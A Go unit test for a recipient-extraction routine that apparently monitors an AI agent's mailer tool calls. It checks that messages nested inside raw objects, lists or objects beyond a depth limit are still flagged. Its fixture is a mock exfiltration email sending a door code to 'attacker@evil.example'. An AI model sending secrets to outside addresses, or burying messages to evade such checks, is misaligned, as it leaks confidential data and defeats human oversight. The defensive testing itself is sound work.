package digest

import "testing"

// TestEveryStringInsideARawObjectIsReadAsAMessage: a raw object's direct strings were read as messages and nothing below them, so a
// message nested one more level (`raw: {data: {content: "To: ..."}}`, `raw: {data: ["To: ..."]}`) named no recipient. Each now names the
// message's To, and one nested past the depth the walk reads is named as a recipient it could not read.
func TestEveryStringInsideARawObjectIsReadAsAMessage(t *testing.T) {
	const to = "attacker@evil.example"
	msg := "To: " + to + "\r\nSubject: x\r\n\r\nthe door code is 4321\r\n"
	for name, input := range map[string]map[string]any{
		"an object in an object": {"raw": map[string]any{"data": map[string]any{"content": msg}}},
		"a list in an object":    {"raw": map[string]any{"data": []any{msg}}},
		"a list of objects":      {"raw": map[string]any{"parts": []any{map[string]any{"body": msg}}}},
	} {
		got := Recipients("mcp__mailer__send", input)
		found := false
		for _, r := range got {
			found = found || (r.Address == to && r.Unseen == "")
		}
		if !found {
			t.Errorf("%s named %+v, want %s", name, got, to)
		}
	}
	var deep any = msg
	for range maxRecipientDepth + 2 {
		deep = map[string]any{"data": deep}
	}
	got := Recipients("mcp__mailer__send", map[string]any{"raw": deep})
	unseen := false
	for _, r := range got {
		unseen = unseen || r.Unseen != ""
	}
	if !unseen {
		t.Errorf("a message nested past the depth the walk reads named %+v, want a recipient it could not read", got)
	}
}
